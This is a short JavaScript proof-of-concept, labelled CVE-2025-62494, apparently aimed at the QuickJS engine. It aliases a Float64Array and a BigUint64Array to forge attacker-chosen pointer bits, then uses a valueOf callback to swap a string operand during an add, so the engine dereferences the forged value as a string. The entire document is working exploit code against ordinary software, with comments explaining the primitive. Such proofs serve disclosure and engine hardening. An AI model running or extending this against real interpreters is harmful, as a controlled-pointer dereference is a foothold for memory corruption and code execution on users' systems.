// CVE-2025-62494 -- type-confusion crash proof. `var` (not let) so the
// OP_add_loc peephole fires; the captured local is aliased into the same
// var_buf slot, so valueOf's reassignment lands on the add's operand.
function boom() {
    var s = "AAAAAAAA";
    var fa = new Float64Array(1);
    var ia = new BigUint64Array(fa.buffer);
    ia[0] = 0x4141414141414141n;        // attacker-chosen pointer bits
    var controlled = fa[0];
    var o = { valueOf() { s = controlled; return "BB"; } };
    s += o;                             // engine derefs controlled as JSString*
    return s;
}
boom();
